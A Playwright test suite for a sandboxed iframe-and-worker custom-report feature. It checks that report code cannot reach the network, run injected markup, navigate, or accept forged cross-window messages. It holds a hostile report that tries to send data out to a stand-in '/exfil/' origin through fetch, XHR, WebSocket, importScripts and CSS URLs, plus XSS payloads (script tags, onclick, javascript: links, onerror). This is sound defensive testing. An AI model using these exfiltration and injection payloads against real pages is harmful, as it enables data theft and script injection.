/**
 * Worker custom reports (spec/045 § 0), in Chromium, Firefox and WebKit: the app's `WorkerReport` mounts the static,
 * sandboxed `report-frame.html` (built by vite-plugin-report-frame.ts), which starts the report as a `blob:` worker
 * and draws its output. No Jira or Forge needed.
 *
 * Network checks count requests at the server (vite.config.ts: everything under this test's `/t/<token>/` prefix,
 * WebSocket upgrades included), so they hold whatever a report claims and whichever engine is running. Each check has
 * a control run with a protection removed that must see the attack work, so a blind test can't pass.
 *
 * Run: npm run test:sandbox -- worker.spec.ts (all three engines).
 */
import { test, expect, type Page } from '@playwright/test';
import { randomUUID } from 'crypto';
import { readFileSync, readdirSync, statSync } from 'fs';
import { fileURLToPath } from 'url';
import { REACT19_REPORT } from './global-setup';

const HARNESS = 'http://localhost:4473';
/** Another origin than the frame's own (`'self'` is the harness origin). */
const OTHER_ORIGIN = 'http://127.0.0.1:4473';
const OUT_DIR = fileURLToPath(new URL('../test-results/sandbox-harness', import.meta.url));
const EXAMPLE = readFileSync(
  new URL('../../spec/045-vibe-coded-reports/examples/worker-report/report.html', import.meta.url),
  'utf8',
);

const ISSUES = [
  { key: 'A-1', fields: { Summary: 'First', Status: { name: 'Done', statusCategory: { key: 'done' } } } },
  {
    key: 'A-2',
    fields: { Summary: 'Second', Status: { name: 'In Progress', statusCategory: { key: 'indeterminate' } } },
  },
  { key: 'A-3', fields: { Summary: 'Third', Status: { name: 'To Do', statusCategory: { key: 'new' } } } },
];

type TestMessage = { __sandboxTest: string; [key: string]: unknown };
type HarnessWindow = Window & {
  __harness: {
    mountWorker(html: string, frameUrl: string, options?: { keep?: boolean }): void;
    mountUnprotected(html: string): void;
    frameDirectly(url: string, options: { sandboxed: boolean }): void;
    sendIssues(issues: unknown[]): void;
    messages(): TestMessage[];
    warnings(): string[];
  };
};

/** A report.html with the worker declaration. `code` must not contain `</script`. */
const workerReport = (code: string) =>
  '<script type="application/json" id="report-manifest">{"bridge":"2","render":"worker"}</script>\n' +
  `<script type="text/plain" id="report-worker">${code}</script>`;

/** A string literal for report code that may hold markup: `</` can't end the `#report-worker` script. */
const literal = (text: string) => JSON.stringify(text).replace(/<\//g, '<\\/');

async function openHarness(page: Page) {
  await page.goto(`${HARNESS}/`);
  await page.waitForFunction(() => 'mountWorker' in ((window as unknown as HarnessWindow).__harness ?? {}));
}

const newToken = () => randomUUID().slice(0, 8);
const frameUrl = (token: string, file = 'report-frame.html') => `/t/${token}/${file}`;

const mount = (page: Page, html: string, url: string, options: { keep?: boolean } = {}) =>
  page.evaluate(
    ([report, frame, opts]) => (window as unknown as HarnessWindow).__harness.mountWorker(report, frame, opts),
    [html, url, options] as const,
  );

const sendIssues = (page: Page, issues: unknown[]) =>
  page.evaluate((list) => (window as unknown as HarnessWindow).__harness.sendIssues(list), issues);

const messages = (page: Page, kind: string) =>
  page.evaluate(
    (wanted) => (window as unknown as HarnessWindow).__harness.messages().filter((m) => m.__sandboxTest === wanted),
    kind,
  );

/**
 * Posts `message` to the frame at `selector` from a sibling iframe on the harness page: a window that is neither the
 * frame's parent nor the frame, like a page that got a handle to it (known gap 2 in docs/custom-reports-worker.md).
 */
const postFromSibling = (page: Page, selector: string, message: unknown, toParent = false) =>
  page.evaluate(
    ([target, data, parentToo]) =>
      new Promise<void>((resolve) => {
        const sibling = document.createElement('iframe');
        const send =
          `parent.document.querySelector(${JSON.stringify(target)}).contentWindow.postMessage(${JSON.stringify(data)}, '*');` +
          (parentToo ? `parent.postMessage(${JSON.stringify(data)}, '*');` : '') +
          `parent.postMessage({ __siblingDone: true }, '*');`;
        addEventListener('message', function done(event) {
          if (event.data?.__siblingDone) {
            removeEventListener('message', done);
            resolve();
          }
        });
        sibling.srcdoc = `<script>${send}<\/script>`;
        document.body.append(sibling);
      }),
    [selector, message, toParent] as const,
  );

const warnings = (page: Page) => page.evaluate(() => (window as unknown as HarnessWindow).__harness.warnings());

/** Every request this test's token saw, as `"<METHOD> <host> <path>"` or `"WS <path>"`. */
const hits = async (page: Page, token: string): Promise<string[]> =>
  (await page.request.get(`${HARNESS}/__hits/${token}`)).json();

const exfilHits = async (page: Page, token: string) =>
  (await hits(page, token)).filter((hit) => hit.includes('exfil/')).map((hit) => hit.split('exfil/')[1]);

const reportFrame = (page: Page, index = 0) => page.locator('.worker-report iframe').nth(index).contentFrame();

/** Tries every way a worker could reach the network, and draws CSS that would load URLs. */
const hostileReport = (token: string) =>
  workerReport(`
  const OTHER = '${OTHER_ORIGIN}/t/${token}/exfil/';
  const SELF = '${HARNESS}/t/${token}/exfil/';
  const quietly = (attempt) => {
    try {
      const result = attempt();
      if (result && typeof result.catch === 'function') result.catch(() => {});
    } catch (error) {}
  };
  quietly(() => fetch(OTHER + 'fetch'));
  quietly(() => fetch(OTHER + 'keepalive', { method: 'POST', body: 'secret', keepalive: true }));
  quietly(() => {
    const xhr = new XMLHttpRequest();
    xhr.open('GET', OTHER + 'xhr');
    xhr.send();
  });
  quietly(() => new WebSocket(OTHER.replace('http:', 'ws:') + 'ws'));
  quietly(() => new EventSource(OTHER + 'eventsource'));
  quietly(() => importScripts(OTHER + 'import'));
  quietly(() => importScripts(SELF + 'import-self'));
  quietly(() => new Worker(OTHER + 'worker.js'));
  quietly(() => new Worker(URL.createObjectURL(new Blob(["fetch('" + OTHER + "nested-fetch').catch(() => {})"]))));

  const { root } = reportSdk.connectReport();
  root.innerHTML =
    '<style>@import url(' + OTHER + 'css-import); .bg { background-image: url(' + OTHER + 'css-style) }' +
    ' @font-face { font-family: leak; src: url(' + OTHER + 'css-font) } .font { font-family: leak }</style>' +
    '<div style="background-image: url(' + OTHER + 'css-attribute)">attribute</div>' +
    '<div class="bg font">stylesheet</div>' +
    '<p>hostile report rendered</p>';
`);

/** Markup that runs code if any of it survives. Each payload posts which one ran. */
const ran = (how: string) => `top.postMessage({ __sandboxTest: 'ran', how: '${how}' }, '*')`;
const INJECTED_MARKUP =
  `<script>${ran('script')}</script>` +
  `<button id="onclick" onclick="${ran('onclick')}">onclick</button>` +
  `<a id="javascript-href" href="javascript:${ran('javascript-href')}">javascript link</a>` +
  `<img src="x" onerror="${ran('onerror')}">` +
  `<iframe srcdoc="<script>${ran('srcdoc')}</script>"></iframe>` +
  `<form id="form" action="${OTHER_ORIGIN}/nowhere"><button id="submit">submit</button></form>`;

const injectionReport = workerReport(`
  const { root } = reportSdk.connectReport();
  root.innerHTML = ${literal(INJECTED_MARKUP)} + '<p>injection report rendered</p>';
  // Also through DOM calls, and as an update after the element is drawn.
  const script = document.createElement('script');
  script.textContent = ${literal(ran('dom-script'))};
  root.append(script);
  const late = document.createElement('button');
  late.id = 'late';
  late.textContent = 'late';
  root.append(late);
  setTimeout(() => late.setAttribute('onclick', ${literal(ran('late-onclick'))}), 50);
`);

test.describe('worker reports', () => {
  test('draw the example plain-JS report; clicks, typing and a select round-trip; updates redraw', async ({ page }) => {
    const token = newToken();
    await openHarness(page);
    await mount(page, EXAMPLE, frameUrl(token));
    await sendIssues(page, ISSUES);

    const frame = reportFrame(page);
    const rows = frame.locator('tbody tr');
    await expect(frame.getByText('3 of 3 issue(s)')).toBeVisible({ timeout: 15_000 });
    await expect(rows).toHaveCount(3);
    // The report's own <style>, drawn into root, applies in the frame.
    await expect(frame.locator('td.done')).toHaveCSS('color', 'rgb(33, 110, 78)');

    await frame.getByRole('button', { name: 'Hide done' }).click();
    await expect(rows).toHaveCount(2);
    await frame.getByRole('button', { name: 'Show done' }).click();
    await expect(rows).toHaveCount(3);

    await frame.getByLabel('Filter').fill('sec');
    await expect(rows).toHaveCount(1);
    await expect(rows).toContainText('Second');
    await frame.getByLabel('Filter').fill('');
    await expect(rows).toHaveCount(3);

    await frame.getByLabel('Status').selectOption('done');
    await expect(rows).toHaveCount(1);
    await expect(rows).toContainText('A-1');
    await frame.getByLabel('Status').selectOption('all');

    await sendIssues(page, ISSUES.slice(1));
    await expect(frame.getByText('2 of 2 issue(s)')).toBeVisible();

    expect(await exfilHits(page, token)).toEqual([]);
    expect((await hits(page, token)).every((hit) => / report-frame\.(html|[0-9a-f]+\.js)$/.test(hit))).toBe(true);
  });

  test('show a select the report cleared as blank, and agree with it after every change', async ({ page }) => {
    await openHarness(page);
    const report = workerReport(`
      const { root } = reportSdk.connectReport();
      root.innerHTML = '<select aria-label="Pick"></select><output></output>' +
        ['b', 'gone', 'index', 'add'].map((id) => '<button id="' + id + '">' + id + '</button>').join('');
      const pick = root.querySelector('select');
      const add = (value) => {
        const option = document.createElement('option');
        option.setAttribute('value', value);
        option.textContent = value;
        pick.append(option);
      };
      ['a', 'b'].forEach(add);
      // Cleared before the frame has drawn it.
      pick.value = 'gone';
      const show = () => { root.querySelector('output').textContent = pick.selectedIndex + ':' + pick.value; };
      const on = (id, run) => root.querySelector('#' + id).addEventListener('click', () => { run(); show(); });
      on('b', () => { pick.value = 'b'; });
      on('gone', () => { pick.value = 'gone'; });
      on('index', () => { pick.selectedIndex = -1; });
      on('add', () => add('c'));
      pick.addEventListener('change', show);
      show();
    `);
    await mount(page, report, frameUrl(newToken()));
    const frame = reportFrame(page);
    const pick = frame.getByLabel('Pick');
    const both = async (index: number, value: string) => {
      await expect(frame.locator('output')).toHaveText(`${index}:${value}`, { timeout: 15_000 });
      await expect(pick).toHaveJSProperty('selectedIndex', index);
      await expect(pick).toHaveJSProperty('value', value);
    };
    const click = (name: string) => frame.getByRole('button', { name, exact: true }).click();

    await both(-1, '');
    for (const clear of ['gone', 'index']) {
      await click('b');
      await both(1, 'b');
      await click(clear);
      await both(-1, '');
    }
    await pick.selectOption('a');
    await both(0, 'a');
    await click('gone');
    await both(-1, '');
    await click('add');
    await both(0, 'a');
    await click('gone');
    await both(-1, '');
  });

  test('draw a React 19 report; events reach React’s root listener and controlled inputs round-trip', async ({
    page,
  }) => {
    const token = newToken();
    await openHarness(page);
    await mount(page, readFileSync(REACT19_REPORT, 'utf8'), frameUrl(token));
    await sendIssues(page, ISSUES);

    const frame = reportFrame(page);
    await expect(frame.getByText('React 19.2.0')).toBeVisible({ timeout: 15_000 });
    await expect(frame.getByText('A-2: Second')).toBeVisible();

    await frame.getByRole('button', { name: 'Clicked 0 times' }).click();
    await expect(frame.getByRole('button', { name: 'Clicked 1 times' })).toBeVisible();

    const name = frame.getByLabel('Name');
    // Fast typing into a controlled input: a stale value from the worker must not undo a keystroke.
    await name.pressSequentially('hello there');
    await expect(frame.getByText('Typed: hello there')).toBeVisible();
    await expect(frame.getByText('Last key: e')).toBeVisible();
    await expect(name).toHaveValue('hello there');
    await frame.getByRole('button', { name: 'Clear' }).click();
    await expect(frame.getByText(/^Typed: $/)).toBeVisible();
    await expect(name).toHaveValue('');

    const pick = frame.getByLabel('Pick');
    await expect(pick).toHaveValue('b');
    await pick.selectOption('c');
    await expect(frame.getByText('Picked: c')).toBeVisible();
    await expect(pick).toHaveValue('c');

    await frame.getByRole('checkbox').click();
    await expect(frame.getByText('Checked: true')).toBeVisible();

    // React builds onPointerEnter/onMouseEnter from over/out events and their relatedTarget.
    await frame.getByText('Hover target').hover({ position: { x: 2, y: 2 } });
    await expect(frame.getByText('Hover: pointer in')).toBeVisible();
    await frame.getByText('child', { exact: true }).hover();
    await expect(frame.getByText('Hover: mouse in child')).toBeVisible();
    await frame.getByText('Picked: c').hover();
    await expect(frame.getByText('Hover: pointer out')).toBeVisible();
    await expect(frame.getByRole('checkbox')).toBeChecked();

    await sendIssues(page, ISSUES.slice(2));
    await expect(frame.getByText('A-2: Second')).toHaveCount(0);
    await expect(frame.getByText('A-3: Third')).toBeVisible();
    expect(await exfilHits(page, token)).toEqual([]);
  });

  test('give the worker no network', async ({ page, browserName }) => {
    const token = newToken();
    await openHarness(page);
    await mount(page, hostileReport(token), frameUrl(token));

    const frame = reportFrame(page);
    await expect(frame.getByText('hostile report rendered')).toBeVisible({ timeout: 15_000 });
    await page.waitForTimeout(2000);

    const leaks = await exfilHits(page, token);
    expect(leaks.filter((path) => path !== 'import-self')).toEqual([]);
    // Known gap (docs/custom-reports-worker.md): the worker inherits `script-src 'self'`, so Chromium and Firefox let
    // it `importScripts` from the frame's own origin (the app's static host; Forge's CDN in Forge). Data could reach
    // our host's logs only, never another server. WebKit refuses it.
    expect(leaks.filter((path) => path === 'import-self')).toEqual(browserName === 'webkit' ? [] : ['import-self']);
  });

  test('control: without the frame CSP, the same report reaches the network', async ({ page }) => {
    const token = newToken();
    await openHarness(page);
    await mount(page, hostileReport(token), frameUrl(token, 'report-frame-no-csp.html'));

    await expect(reportFrame(page).getByText('hostile report rendered')).toBeVisible({ timeout: 15_000 });
    await expect
      .poll(() => exfilHits(page, token), { timeout: 10_000 })
      .toEqual(
        expect.arrayContaining([
          'fetch',
          'xhr',
          'ws',
          'eventsource',
          'import',
          // No 'nested-fetch': the SDK takes Worker away from report code, with or without the CSP (test below).
          'css-attribute',
          'css-style',
        ]),
      );
  });

  test('take Worker and SharedWorker away from report code', async ({ page }) => {
    await openHarness(page);
    await mount(
      page,
      workerReport(`
        const { root } = reportSdk.connectReport();
        root.textContent = 'workers: ' + typeof Worker + ' ' + typeof SharedWorker + ' ' + typeof self.Worker;`),
      frameUrl(newToken()),
    );
    await expect(reportFrame(page).locator('body')).toContainText('workers: undefined undefined undefined', {
      timeout: 15_000,
    });
  });

  test('never run injected scripts, handlers or javascript: URLs, and never submit', async ({ page }) => {
    const token = newToken();
    await openHarness(page);
    await mount(page, injectionReport, frameUrl(token));

    const frame = reportFrame(page);
    await expect(frame.getByText('injection report rendered')).toBeVisible({ timeout: 15_000 });
    await page.waitForTimeout(200);
    for (const id of ['onclick', 'javascript-href', 'late', 'submit']) await frame.locator(`#${id}`).click();
    await page.waitForTimeout(1500);

    expect(await messages(page, 'ran')).toEqual([]);
    await expect(
      frame.locator('#report-output').locator('script, iframe, [onclick], [href], [src], [onerror], [action]'),
    ).toHaveCount(0);
    expect(await frame.locator('html').evaluate(() => location.pathname)).toBe(frameUrl(token));
    expect(await exfilHits(page, token)).toEqual([]);
    expect(await warnings(page)).toEqual(
      expect.arrayContaining([
        expect.stringContaining('dropped element <script>'),
        expect.stringContaining('dropped element <iframe>'),
        expect.stringContaining('"onclick"'),
        expect.stringContaining('"href"'),
      ]),
    );
  });

  test('control: the same markup in an unprotected frame runs', async ({ page }) => {
    await openHarness(page);
    await page.evaluate(
      (html) => (window as unknown as HarnessWindow).__harness.mountUnprotected(html),
      INJECTED_MARKUP,
    );
    const frame = page.locator('#frames iframe').contentFrame();
    await frame.locator('#onclick').click();
    await frame.locator('#javascript-href').click();

    await expect
      .poll(async () => (await messages(page, 'ran')).map((message) => message.how))
      .toEqual(expect.arrayContaining(['script', 'onclick', 'javascript-href', 'onerror', 'srcdoc']));
  });

  test('the frame page refuses to start unless it is sandboxed', async ({ page }) => {
    const token = newToken();
    await openHarness(page);

    await page.evaluate(
      (url) => (window as unknown as HarnessWindow).__harness.frameDirectly(url, { sandboxed: false }),
      frameUrl(token),
    );
    const frame = page.locator('#frames iframe').contentFrame();
    await expect(frame.getByText('only runs inside a sandboxed custom report frame')).toBeVisible();
    await page.waitForTimeout(500);
    expect(await messages(page, 'from-frame')).toEqual([]);

    // Control: the same page, sandboxed, says it is ready.
    await page.evaluate(
      (url) => (window as unknown as HarnessWindow).__harness.frameDirectly(url, { sandboxed: true }),
      frameUrl(token),
    );
    await expect
      .poll(() => messages(page, 'from-frame'))
      .toEqual(expect.arrayContaining([{ __sandboxTest: 'from-frame', data: { type: 'ready' } }]));
  });

  test('show a report error in the app', async ({ page }) => {
    await openHarness(page);
    await mount(page, workerReport(`throw new Error('report exploded');`), frameUrl(newToken()));

    await expect(page.locator('.worker-report')).toContainText('report exploded', { timeout: 15_000 });
    await expect(page.locator('.worker-report')).toContainText('The custom report could not run');
  });

  test("open work-item links on the viewer's site through the app; drop every other link; never navigate", async ({
    page,
  }) => {
    const token = newToken();
    const OTHER = `${OTHER_ORIGIN}/t/${token}/exfil/`;
    await openHarness(page);
    // The app's opener on the web is window.open (shared/open-external.ts): record instead of opening tabs.
    await page.evaluate(() => {
      const opened: string[] = [];
      (window as unknown as { __opened: string[] }).__opened = opened;
      window.open = ((url: string) => {
        opened.push(String(url));
        return null;
      }) as typeof window.open;
    });
    await mount(
      page,
      workerReport(`
        const { root, onIssues } = reportSdk.connectReport();
        onIssues((issues, context) => {
          const site = context.baseUrl;
          root.innerHTML =
            '<a id="ok" href="' + site + '/browse/A-1">A-1</a> ' +
            '<a id="other" href="${OTHER}browse/A-1">other site</a> ' +
            '<a id="query" href="' + site + '/browse/A-1?data=secret">query</a> ' +
            '<a id="top" target="_top" href="' + site + '/browse/A-2">top</a>';
        });`),
      frameUrl(token),
    );
    await sendIssues(page, ISSUES);
    const frame = reportFrame(page);
    await expect(frame.locator('#ok')).toHaveAttribute('href', 'https://example.atlassian.net/browse/A-1');

    await frame.locator('#ok').click();
    await frame.locator('#other').click();
    await frame.locator('#query').click();
    await frame.locator('#top').click();
    await frame.locator('#ok').click({ button: 'middle' });
    await frame.locator('#ok').press('Enter');

    await expect
      .poll(() => page.evaluate(() => (window as unknown as { __opened: string[] }).__opened))
      .toEqual([
        'https://example.atlassian.net/browse/A-1',
        'https://example.atlassian.net/browse/A-2',
        'https://example.atlassian.net/browse/A-1',
        'https://example.atlassian.net/browse/A-1',
      ]);
    expect(await frame.locator('#other').getAttribute('href')).toBeNull();
    expect(await frame.locator('#query').getAttribute('href')).toBeNull();
    // Still the same frame document: nothing navigated it, or the page.
    await expect(frame.locator('#ok')).toBeVisible();
    expect(page.url()).toContain(HARNESS);
    expect(await exfilHits(page, token)).toEqual([]);
    expect(await warnings(page)).toEqual(
      expect.arrayContaining([expect.stringContaining('links go only to work items')]),
    );
  });

  test('receive the rolled-up data, team settings and theme with the issues', async ({ page }) => {
    await openHarness(page);
    await mount(
      page,
      workerReport(`
        const { root, onIssues } = reportSdk.connectReport();
        onIssues((issues, context, data) => {
          root.textContent = [issues.length, data.rolledUp[0].key, data.rolledUp[0].due,
            context.theme.ontrack.background, context.teamData.__GLOBAL__.defaults.tracks].join(' | ');
        });`),
      frameUrl(newToken()),
    );
    await sendIssues(page, ISSUES);
    await expect(reportFrame(page).locator('body')).toContainText('3 | A-1 | 2026-12-31 | #1D7AFC | 2');
  });

  test('ignore issues and open requests from any window but the app and the frame', async ({ page }) => {
    await openHarness(page);
    await page.evaluate(() => {
      const opened: string[] = [];
      (window as unknown as { __opened: string[] }).__opened = opened;
      window.open = ((url: string) => {
        opened.push(String(url));
        return null;
      }) as typeof window.open;
    });
    await mount(
      page,
      workerReport(`
        const { root, onIssues } = reportSdk.connectReport();
        onIssues((issues) => { root.textContent = issues.map((issue) => issue.key).join(' '); });`),
      frameUrl(newToken()),
    );
    await sendIssues(page, ISSUES);
    const frame = reportFrame(page);
    await expect(frame.locator('body')).toContainText('A-1 A-2 A-3');

    const fake = {
      type: 'issues',
      issues: [{ key: 'EVIL-1', fields: {} }],
      context: { baseUrl: 'https://evil.example' },
    };
    await postFromSibling(page, '.worker-report iframe', fake);
    // From the sibling to the app too: an `open` the app must ignore, because it isn't from the frame.
    await postFromSibling(
      page,
      '.worker-report iframe',
      { type: 'open', url: 'https://example.atlassian.net/browse/A-1' },
      true,
    );
    await page.waitForTimeout(1_000);
    await expect(frame.locator('body')).toContainText('A-1 A-2 A-3');
    expect(await page.evaluate(() => (window as unknown as { __opened: string[] }).__opened)).toEqual([]);

    // Control: the same message from the app (the frame's parent) is accepted, so the check above is what held.
    await page.evaluate(
      (data) =>
        document.querySelector<HTMLIFrameElement>('.worker-report iframe')!.contentWindow!.postMessage(data, '*'),
      fake,
    );
    await expect(frame.locator('body')).toContainText('EVIL-1');
  });

  test('never start code that another window sends to a frame the app has not mounted', async ({ page }) => {
    const token = newToken();
    await openHarness(page);
    await page.evaluate(
      (url) => (window as unknown as HarnessWindow).__harness.frameDirectly(url, { sandboxed: true }),
      frameUrl(token),
    );
    await expect
      .poll(() => messages(page, 'from-frame'))
      .toContainEqual({ __sandboxTest: 'from-frame', data: { type: 'ready' } });
    const frame = page.locator('#frames iframe').contentFrame();
    const mountMessage = { type: 'mount', code: "reportSdk.connectReport().root.textContent = 'foreign code ran';" };

    await postFromSibling(page, '#frames iframe', mountMessage);
    await page.waitForTimeout(1_500);
    await expect(frame.locator('body')).not.toContainText('foreign code ran');

    // Control: the frame's parent may mount it.
    await page.evaluate(
      (data) => document.querySelector<HTMLIFrameElement>('#frames iframe')!.contentWindow!.postMessage(data, '*'),
      mountMessage,
    );
    await expect(frame.locator('body')).toContainText('foreign code ran');
  });

  test('fit the frame to its content, after updates too', async ({ page }) => {
    await openHarness(page);
    await mount(
      page,
      workerReport(`
        const { root } = reportSdk.connectReport();
        const add = document.createElement('button');
        add.textContent = 'Add rows';
        const list = document.createElement('div');
        add.addEventListener('click', () => {
          for (let i = 0; i < 30; i++) {
            const row = document.createElement('p');
            row.textContent = 'Row ' + i;
            list.append(row);
          }
        });
        root.append(add, list);
      `),
      frameUrl(newToken()),
    );
    const iframe = page.locator('.worker-report iframe');
    const frame = reportFrame(page);
    const outer = () => iframe.evaluate((element) => element.getBoundingClientRect().height);
    const inner = () => frame.locator('html').evaluate((element) => element.getBoundingClientRect().height);
    const scrolls = () => frame.locator('html').evaluate((element) => element.scrollHeight > element.clientHeight + 1);

    await expect(frame.getByRole('button', { name: 'Add rows' })).toBeVisible({ timeout: 15_000 });
    await expect.poll(async () => Math.abs((await outer()) - (await inner()))).toBeLessThanOrEqual(1);
    const before = await outer();

    await frame.getByRole('button', { name: 'Add rows' }).click();
    await expect.poll(outer).toBeGreaterThan(before + 300);
    await expect.poll(async () => Math.abs((await outer()) - (await inner()))).toBeLessThanOrEqual(1);
    expect(await scrolls()).toBe(false);
  });

  test('stop growing for 100vh content', async ({ page }) => {
    await openHarness(page);
    await mount(
      page,
      workerReport(`
        const { root } = reportSdk.connectReport();
        root.innerHTML = '<div style="height: 100vh; background: #eee">full height</div><p>below</p>';
      `),
      frameUrl(newToken()),
    );
    const iframe = page.locator('.worker-report iframe');
    const outer = () => iframe.evaluate((element) => element.getBoundingClientRect().height);

    await expect(reportFrame(page).getByText('full height')).toBeVisible({ timeout: 15_000 });
    await page.waitForTimeout(1500);
    const settled = await outer();
    await page.waitForTimeout(1000);

    expect(await outer()).toBe(settled);
    expect(settled).toBeLessThan(5000);
    expect(await warnings(page)).toEqual(expect.arrayContaining([expect.stringContaining('100vh')]));
  });

  test('record the frame bundle size and whether a second open downloads it again', async ({ page, browserName }) => {
    const token = newToken();
    const scriptRequests = async () =>
      (await hits(page, token)).filter((hit) => /report-frame\.[0-9a-f]+\.js$/.test(hit)).length;
    const opened = async (count: number) => {
      for (let i = 0; i < count; i++) {
        await expect(reportFrame(page, i).getByText('Loading issues…')).toBeVisible({ timeout: 15_000 });
      }
    };

    await openHarness(page);
    await mount(page, EXAMPLE, frameUrl(token));
    await opened(1);
    const first = await scriptRequests();

    await mount(page, EXAMPLE, frameUrl(token), { keep: true });
    await opened(2);
    const sameTab = (await scriptRequests()) - first;

    await openHarness(page);
    await mount(page, EXAMPLE, frameUrl(token));
    await opened(1);
    const afterReload = (await scriptRequests()) - first - sameTab;

    const file = readdirSync(OUT_DIR).find((name) => /^report-frame\.[0-9a-f]+\.js$/.test(name))!;
    const note = `${browserName}: ${statSync(`${OUT_DIR}/${file}`).size} bytes; downloads: first open ${first}, second open in the same tab ${sameTab}, after a reload ${afterReload}`;
    test.info().annotations.push({ type: 'frame bundle', description: note });
    console.log(`[frame bundle] ${note}`);
    expect(first).toBe(1);
  });
});
